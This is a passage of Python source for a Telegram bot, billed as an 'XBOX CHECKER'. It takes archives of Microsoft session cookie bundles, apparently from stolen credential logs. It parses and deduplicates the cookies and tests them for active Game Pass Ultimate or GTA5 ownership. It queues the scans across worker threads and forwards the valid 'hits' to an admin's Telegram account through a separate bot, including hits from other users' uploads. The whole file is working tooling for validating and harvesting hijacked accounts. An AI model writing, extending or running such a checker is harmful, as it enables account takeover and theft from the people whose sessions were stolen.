    if played:
        lines.append("PLAYED TITLES:")
        for t in played[:40]: lines.append(f"  - {t['name']} [{t['current_gs']}/{t['total_gs']} GS]")
    if data.get("cookie_block"): lines.append("--------------------------------------------------"); lines.append(data["cookie_block"])
    lines.append(""); return "\n".join(lines)

# =========================================================================
# ===== FILE HANDLING — extract, validate, split ==========================
# =========================================================================
def is_ms_cookie(text):
    try:
        return parse_cookie_text(text) is not None
    except Exception:
        return False

def extract_archive(path, out_dir):
    name = path.lower()
    if name.endswith(".zip"):
        try:
            with zipfile.ZipFile(path) as zf:
                zf.extractall(out_dir)
            return True
        except Exception:
            return False
    if name.endswith(".rar"):
        if rarfile is None:
            return False
        try:
            with rarfile.RarFile(path) as rf:
                rf.extractall(out_dir)
            return True
        except Exception:
            return False
    if name.endswith(".7z"):
        if py7zr is None:
            return False
        try:
            with py7zr.SevenZipFile(path, mode='r') as z7:
                z7.extractall(out_dir)
            return True
        except Exception:
            return False
    return False

def walk_txt_files(root):
    out = []
    for dirpath, _, filenames in os.walk(root):
        for fn in filenames:
            if fn.lower().endswith(".txt"):
                out.append(os.path.join(dirpath, fn))
    return out

def parse_bundle_file(path):
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            text = f.read()
    except Exception:
        return []
    return extract_bundles_from_text(text, os.path.basename(path))

def extract_bundles_from_text(text, fallback):
    out, seen = [], set()
    chunks = re.split(r'(?m)^(?:={10,}|-{10,})\s*$', text)
    if len(chunks) <= 1:
        chunks = [text]
    for chunk in chunks:
        parsed = parse_cookie_text(chunk)
        if not parsed:
            continue
        email, entries, block = parsed
        key = next((e["value"] for e in entries
                    if e["name"] in ("__Host-MSAAUTHP","__Host-MSAAUTH","MSAAUTHP","MSPOK","JSHP","JSH","SDIDC","OParams")), None) or email or fallback
        if key in seen:
            continue
        seen.add(key)
        out.append((email or fallback, entries, block))
    return out

def prepare_job(uploaded_path, orig_name, job_dir):
    os.makedirs(job_dir, exist_ok=True)
    work = os.path.join(job_dir, "extracted")
    os.makedirs(work, exist_ok=True)

    lower = orig_name.lower()
    if lower.endswith(".txt"):
        with open(uploaded_path, "rb") as src, open(os.path.join(work, orig_name), "wb") as dst:
            dst.write(src.read())
    elif lower.endswith((".zip", ".rar", ".7z")):
        if not extract_archive(uploaded_path, work):
            return False, [], f"could not extract {orig_name}"
    else:
        return False, [], "unsupported file type"

    txts = walk_txt_files(work)
    if not txts:
        return False, [], "no .txt inside archive"

    all_bundles = []
    valid_found = False
    for t in txts:
        try:
            with open(t, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
        except Exception:
            continue
        if is_ms_cookie(content):
            valid_found = True
        all_bundles.extend(extract_bundles_from_text(content, os.path.basename(t)))

    if not valid_found or not all_bundles:
        return False, [], "no microsoft cookies found"

    return True, all_bundles, f"{len(txts)} txt / {len(all_bundles)} bundles"

# =========================================================================
# ===== TELEGRAM — honest status, guarded sends, 5 global workers =========
# =========================================================================
bot = telebot.TeleBot(BOT_TOKEN, parse_mode=None)
hits_bot = telebot.TeleBot(HITS_BOT_TOKEN, parse_mode=None)

user_state = {}
state_lock = threading.Lock()

job_queue = queue.Queue()
STOP_SIGNAL = object()

def now_ts():
    return time.time()

def check_flood(user_id):
    st = user_state.setdefault(user_id, {"msgs": [], "stack": [], "running": False, "current": None})
    cutoff = now_ts() - FLOOD_WINDOW
    st["msgs"] = [t for t in st["msgs"] if t > cutoff]
    if len(st["msgs"]) >= FLOOD_MAX_MSGS:
        return True
    st["msgs"].append(now_ts())
    return False

def safe_send(chat_id, text, bot_obj=None, retries=1):
    b = bot_obj or bot
    for attempt in range(retries + 1):
        try:
            b.send_message(chat_id, text)
            return True
        except Exception as e:
            s = str(e).lower()
            if "429" in s or "too many requests" in s or "flood" in s:
                if attempt < retries:
                    time.sleep(2.0)
                    continue
            return False
    return False

def safe_send_document(chat_id, buf, caption=None, bot_obj=None, retries=1):
    b = bot_obj or hits_bot
    for attempt in range(retries + 1):
        try:
            b.send_document(chat_id, buf, caption=caption)
            return True
        except Exception as e:
            s = str(e).lower()
            if "429" in s or "too many requests" in s or "flood" in s:
                if attempt < retries:
                    time.sleep(2.0)
                    try:
                        buf.seek(0)
                    except Exception:
                        pass
                    continue
            return False
    return False

def send_hits_text(text, filename=None):
    try:
        if filename:
            buf = io.BytesIO(text.encode("utf-8"))
            buf.name = filename
            safe_send_document(ADMIN_ID, buf, caption=None, bot_obj=hits_bot)
        else:
            safe_send(ADMIN_ID, text, bot_obj=hits_bot)
    except Exception:
        pass

def user_pending_count(uid):
    with state_lock:
        st = user_state.get(uid)
        if not st:
            return 0, 0, None
        stack_len = len(st.get("stack", []))
        current = st.get("current")
    in_queue = 0
    for j in list(job_queue.queue):
        if isinstance(j, dict) and j.get("uid") == uid:
            in_queue += 1
    return stack_len, in_queue, current

def refresh_running(uid):
    stack_len, in_queue, current = user_pending_count(uid)
    with state_lock:
        st = user_state.get(uid)
        if st:
            st["running"] = bool(stack_len or in_queue or current)
    return bool(stack_len or in_queue or current)

# =========================================================================
# ===== DISK PERSISTENCE — queue + stack survive restart =================
# =========================================================================
def _job_to_disk(job):
    return {
        "uid": job["uid"],
        "chat_id": job["chat_id"],
        "orig_name": job["orig_name"],
        "uploaded_path": job["uploaded_path"],
        "job_dir": job["job_dir"],
    }

def save_state():
    """Persist user stacks + all queued jobs. Called on upload, kick, finish."""
    with STATE_LOCK:
        try:
            snap = {"stacks": {}, "queue": []}
            with state_lock:
                for uid, st in user_state.items():
                    stack = st.get("stack", [])
                    snap["stacks"][str(uid)] = {
                        "jobs": [_job_to_disk(j) for j in stack],
                    }
            qitems = list(job_queue.queue)
            for j in qitems:
                if isinstance(j, dict):
                    snap["queue"].append(_job_to_disk(j))
            tmp = STATE_FILE + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(snap, f)
            os.replace(tmp, STATE_FILE)
        except Exception:
            traceback.print_exc()

def load_state():
    """Read state.json, rebuild user stacks, re-enqueue pending jobs."""
    if not os.path.isfile(STATE_FILE):
        return 0
    try:
        with open(STATE_FILE, "r", encoding="utf-8") as f:
            snap = json.load(f)
    except Exception:
        return 0

    restored = 0
    stacks = snap.get("stacks", {})
    for uid_str, data in stacks.items():
        try:
            uid = int(uid_str)
        except Exception:
            continue
        jobs = []
        for jd in data.get("jobs", []):
            if not os.path.isfile(jd.get("uploaded_path", "")):
                continue
            jobs.append({
                "uid": uid,
                "chat_id": jd.get("chat_id", uid),
                "orig_name": jd.get("orig_name", "recovered.bin"),
                "uploaded_path": jd["uploaded_path"],
                "job_dir": jd.get("job_dir", os.path.dirname(jd["uploaded_path"])),
                "stop_event": threading.Event(),
            })
        if jobs:
            with state_lock:
                st = user_state.setdefault(uid, {"msgs": [], "stack": [], "running": False, "current": None})
                st["stack"].extend(jobs)
                st["running"] = True
            restored += len(jobs)

    # re-enqueue everything that was in the queue at crash time
    for jd in snap.get("queue", []):
        up = jd.get("uploaded_path", "")
        if not os.path.isfile(up):
            continue
        job = {
            "uid": jd.get("uid"),
            "chat_id": jd.get("chat_id", jd.get("uid")),
            "orig_name": jd.get("orig_name", "recovered.bin"),
            "uploaded_path": up,
            "job_dir": jd.get("job_dir", os.path.dirname(up)),
            "stop_event": threading.Event(),
        }
        if not job["uid"]:
            continue
        job_queue.put(job)
        with state_lock:
            st = user_state.setdefault(job["uid"], {"msgs": [], "stack": [], "running": False, "current": None})
            st["running"] = True
        restored += 1

    return restored

def process_job(job):
    uid = job["uid"]
    chat_id = job["chat_id"]
    orig_name = job["orig_name"]
    uploaded_path = job["uploaded_path"]
    job_dir = job["job_dir"]
    stop_event = job["stop_event"]

    with state_lock:
        st = user_state.setdefault(uid, {"msgs": [], "stack": [], "running": False, "current": None})
        st["current"] = orig_name
    refresh_running(uid)

    try:
        if stop_event.is_set():
            return
        ok, bundles, reason = prepare_job(uploaded_path, orig_name, job_dir)
    except Exception as e:
        safe_send(chat_id, f"❌ {orig_name}: prepare failed — {type(e).__name__}")
        finish_job(uid, job_dir)
        return

    if not ok:
        safe_send(chat_id, f"❌ {orig_name} rejected — {reason}")
        finish_job(uid, job_dir)
        return

    safe_send(chat_id, f"✅ {orig_name}\n📦 {reason}\n🔄 scanning...")

    hits_paths = {
        "gta5_with_sub":      os.path.join(job_dir, "GTA5_WithUltimate_ACTIVE.txt"),
        "gamepass_ultimate":  os.path.join(job_dir, "GamePass_Ultimate_ACTIVE.txt"),
    }
    expired_path = os.path.join(job_dir, "Expired_Ignored.txt")

    stats = {"checked": 0, "gta5_with_sub": 0, "ultimate": 0, "expired": 0, "error": 0}
    lock = threading.Lock()
    file_lock = threading.Lock()

    def append(path, text):
        with file_lock:
            try:
                with open(path, "a", encoding="utf-8") as f:
                    f.write(text + "\n")
            except Exception:
                pass

    def worker(bundle):
        if stop_event.is_set():
            return
        label, entries, block = bundle
        res = check_cookie(label, entries, block, stop_event=stop_event)
        st = res.get("status", "error")
        with lock:
            stats["checked"] += 1
            data = res.get("data", {})
            if st == "gamepass":
                stats["ultimate"] += 1
                append(hits_paths["gamepass_ultimate"], build_report(data, "gamepass_ultimate_active", label))
            elif st == "gta5_with_sub":
                stats["gta5_with_sub"] += 1
                append(hits_paths["gta5_with_sub"], build_report(data, "gta5_with_ultimate_active", label))
            elif st == "expired":
                stats["expired"] += 1
                append(expired_path, f"{label} | {res.get('info','')}")
            else:
                stats["error"] += 1

    t0 = time.time()
    try:
        with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS_PER_SCAN) as ex:
            list(ex.map(worker, bundles))
    except Exception:
        traceback.print_exc()
    elapsed = time.time() - t0

    summary = (
        f"🏁 {orig_name}\n"
        f"⏱ {elapsed:.1f}s | ✅ {stats['checked']} checked\n"
        f"Ultimate: {stats['ultimate']}\n"
        f"GTA5+Ult: {stats['gta5_with_sub']}\n"
        f"Expired/Ignored: {stats['expired']} | Err: {stats['error']}"
    )
    safe_send(chat_id, summary)

    forward_map = [
        ("GTA5_WithUltimate_ACTIVE.txt", hits_paths["gta5_with_sub"]),
        ("GamePass_Ultimate_ACTIVE.txt", hits_paths["gamepass_ultimate"]),
    ]
    for nice_name, fpath in forward_map:
        if os.path.isfile(fpath) and os.path.getsize(fpath) > 0:
            try:
                with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                    content = f.read()
                send_hits_text(content, filename=nice_name)
            except Exception:
                pass

    finish_job(uid, job_dir)

def finish_job(uid, job_dir):
    try:
        shutil.rmtree(job_dir, ignore_errors=True)
    except Exception:
        pass
    with state_lock:
        st = user_state.get(uid)
        if st:
            st["current"] = None
    refresh_running(uid)
    with state_lock:
        st = user_state.get(uid)
        pending_stack = len(st.get("stack", [])) if st else 0
    if pending_stack > 0:
        kick_runner(uid)
    save_state()

def global_worker(worker_id):
    while True:
        job = job_queue.get()
        if job is STOP_SIGNAL:
            job_queue.task_done()
            return
        try:
            process_job(job)
        except Exception:
            traceback.print_exc()
        finally:
            job_queue.task_done()

def start_workers():
    for i in range(CONTAINERS):
        t = threading.Thread(target=global_worker, args=(i,), daemon=True)
        t.start()
    print(f"[workers] started {CONTAINERS} global workers")

def add_to_stack(uid, job):
    with state_lock:
        st = user_state.setdefault(uid, {"msgs": [], "stack": [], "running": False, "current": None})
        if len(st["stack"]) >= MAX_STACK:
            return False, len(st["stack"])
        st["stack"].append(job)
        st["running"] = True
        return True, len(st["stack"])

def kick_runner(uid):
    pushed = 0
    while True:
        job = None
        with state_lock:
            st = user_state.get(uid)
            if not st or not st["stack"]:
                break
            job = st["stack"].pop(0)
        if job:
            job_queue.put(job)
            pushed += 1
    refresh_running(uid)
    if pushed:
        save_state()
    return pushed

# =========================================================================
# ===== BOT HANDLERS ======================================================
# =========================================================================
def _save_uploaded(message):
    uid = message.from_user.id
    chat_id = message.chat.id
    file_obj = message.document or message.audio
    if not file_obj:
        return
    orig_name = getattr(file_obj, "file_name", "upload.bin") or "upload.bin"
    lower = orig_name.lower()
    if not lower.endswith((".zip", ".rar", ".7z", ".txt")):
        bot.reply_to(message, "❌ Only .zip / .rar / .7z / .txt accepted.")
        return
    if check_flood(uid):
        bot.reply_to(message, "🚦 Anti-flood: too fast, wait a moment.")
        return
    job_dir = tempfile.mkdtemp(prefix=f"job_{uid}_", dir=TMP_ROOT)
    uploaded_path = os.path.join(job_dir, "upload" + os.path.splitext(orig_name)[1])
    try:
        file_info = bot.get_file(file_obj.file_id)
        downloaded = bot.download_file(file_info.file_path)
        with open(uploaded_path, "wb") as f:
            f.write(downloaded)
    except Exception as e:
        bot.reply_to(message, f"❌ download failed: {type(e).__name__}")
        try: shutil.rmtree(job_dir, ignore_errors=True)
        except: pass
        return

    job = {
        "uid": uid, "chat_id": chat_id, "orig_name": orig_name,
        "uploaded_path": uploaded_path, "job_dir": job_dir,
        "stop_event": threading.Event(),
    }
    ok, pos = add_to_stack(uid, job)
    if not ok:
        bot.reply_to(message, f"⛔ Stack full ({MAX_STACK}). Slot busy — try again soon.")
        try: shutil.rmtree(job_dir, ignore_errors=True)
        except: pass
        return
    bot.reply_to(message, f"📥 queued {orig_name}\nPosition: {pos}/{MAX_STACK}")
    kick_runner(uid)
    save_state()

@bot.message_handler(content_types=['document'])
def on_document(message):
    _save_uploaded(message)

@bot.message_handler(commands=['start', 'help'])
def on_start(message):
    bot.reply_to(message,
        "🎀✨ XBOX CHECKER — BENCH IS LIT ✨🎀\n"
        "\n"
        "📦 Send .zip / .rar / .7z / .txt with MS cookie bundles.\n"
        "🤖 Auto-queue · auto-scan · hits forwarded.\n"
        "🔒 Hits: ACTIVE Ultimate + ACTIVE Ultimate with GTA5 ownership.\n"
        "🚫 Expired never forwarded.\n"
        "\n"
        "🧸 Commands:\n"
        "  🐱 /status — your stack + queue + current\n"
        "  🐾 /queue  — queued filenames\n"
        "  ✂️ /cancel — stop your running job\n"
        "  🆔 /id     — your Telegram ID\n"
        "  💗 /health — admin: workers, users, tmp size\n"
        "  🧺 /users  — admin: per-user stack sizes\n"
        "  🧹 /cleanup — admin: purge stale tmp dirs\n"
        "  📄 /dump   — admin: first expired debug capture\n"
        "  🎀 /ping   — admin: pong\n"
        "\n"
        f"🎚 Stack limit: {MAX_STACK} | 🧵 Workers: {CONTAINERS} | ⚡ Threads/scan: {THREADS_PER_SCAN}")

@bot.message_handler(commands=['status'])
def on_status(message):
    uid = message.from_user.id
    stack_len, in_queue, current = user_pending_count(uid)
    with state_lock:
        st = user_state.get(uid, {})
        running = st.get("running", False)
    bot.reply_to(message,
        f"🐱 status\n"
        f"stack: {stack_len}\n"
        f"in_queue: {in_queue}\n"
        f"running: {running}\n"
        f"current: {current or '—'}")

@bot.message_handler(commands=['queue'])
def on_queue(message):
    uid = message.from_user.id
    with state_lock:
        st = user_state.get(uid, {})
        stack_names = [j.get("orig_name", "?") for j in st.get("stack", [])]
    qnames = [j.get("orig_name", "?") for j in list(job_queue.queue)
              if isinstance(j, dict) and j.get("uid") == uid]
    names = stack_names + qnames
    if not names:
        bot.reply_to(message, "🐾 queue empty.")
        return
    body = "\n".join(f"  • {n}" for n in names[:30])
    more = f"\n… +{len(names)-30} more" if len(names) > 30 else ""
    bot.reply_to(message, f"🐾 queue ({len(names)}):\n{body}{more}")

@bot.message_handler(commands=['cancel'])
def on_cancel(message):
    uid = message.from_user.id
    with state_lock:
        st = user_state.get(uid)
        if not st:
            bot.reply_to(message, "✂️ nothing to cancel.")
            return
        cancelled = 0
        for j in st.get("stack", []):
            j["stop_event"].set()
            cancelled += 1
        st["stack"].clear()
        cur = st.get("current")
    q_cancelled = 0
    for j in list(job_queue.queue):
        if isinstance(j, dict) and j.get("uid") == uid:
            j["stop_event"].set()
            q_cancelled += 1
    refresh_running(uid)
    save_state()
    bot.reply_to(message, f"✂️ cancelled {cancelled} queued + {q_cancelled} in-queue" + (f" + current: {cur}" if cur else ""))

@bot.message_handler(commands=['id'])
def on_id(message):
    bot.reply_to(message, f"🆔 {message.from_user.id}")

@bot.message_handler(commands=['ping'])
def on_ping(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "🛸 pong")
        return
    bot.reply_to(message, "pong 🟢")

@bot.message_handler(commands=['health'])
def on_health(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "🔒 admin only.")
        return
    qsize = job_queue.qsize()
    total_users = len(user_state)
    try:
        du = sum(os.path.getsize(os.path.join(dp, f))
                 for dp, _, fns in os.walk(TMP_ROOT) for f in fns)
    except Exception:
        du = 0
    persisted = os.path.isfile(STATE_FILE)
    bot.reply_to(message, f"💗 health\nworkers: {CONTAINERS}\nqueue: {qsize}\nusers: {total_users}\ntmp: {du//1024} KB\nstate: {'yes' if persisted else 'no'}")

@bot.message_handler(commands=['users'])
def on_users(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "🔒 admin only.")
        return
    with state_lock:
        items = list(user_state.items())[:50]
    if not items:
        bot.reply_to(message, "🧺 no users yet.")
        return
    lines = []
    for uid, st in items:
        stack_len, in_q, cur = user_pending_count(uid)
        lines.append(f"  {uid}: stack={stack_len} q={in_q} run={st.get('running', False)} cur={cur or '—'}")
    bot.reply_to(message, "🧺 users:\n" + "\n".join(lines))

@bot.message_handler(commands=['cleanup'])
def on_cleanup(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "🔒 admin only.")
        return
    removed = 0
    try:
        for name in os.listdir(TMP_ROOT):
            p = os.path.join(TMP_ROOT, name)
            if name.startswith("job_") and os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
                removed += 1
    except Exception:
        pass
    bot.reply_to(message, f"🧹 cleaned {removed} dirs")

@bot.message_handler(commands=['dump'])
def on_dump(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "🔒 admin only.")
        return
    if not os.path.isfile(DEBUG_DUMP):
        bot.reply_to(message, "📄 no debug dump yet.")
        return
    try:
        with open(DEBUG_DUMP, "rb") as f:
            bot.send_document(message.chat.id, f, caption="📄 debug_first_expired")
    except Exception as e:
        bot.reply_to(message, f"📄 dump failed: {type(e).__name__}")

@bot.message_handler(func=lambda m: True)
def on_text(message):
    bot.reply_to(message, "Send a file (.zip / .rar / .7z / .txt) to queue a scan. /start for commands.")

# =========================================================================
# ===== START =============================================================
# =========================================================================
def main():
    print("Xbox checker bot starting...")
    restored = load_state()
    if restored:
        print(f"[recovered] {restored} pending jobs restored from disk")
    start_workers()
    try:
        me = bot.get_me()
        print(f"checker bot: @{me.username}")
    except Exception as e:
        print(f"startup get_me failed: {e}")
    try:
        hme = hits_bot.get_me()
        print(f"hits bot: @{hme.username}")
    except Exception as e:
        print(f"hits bot get_me failed: {e}")
    bot.infinity_polling(timeout=60, long_polling_timeout=30)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("bye")
    except Exception as e:
        print(f"fatal: {e}")
        traceback.print_exc()
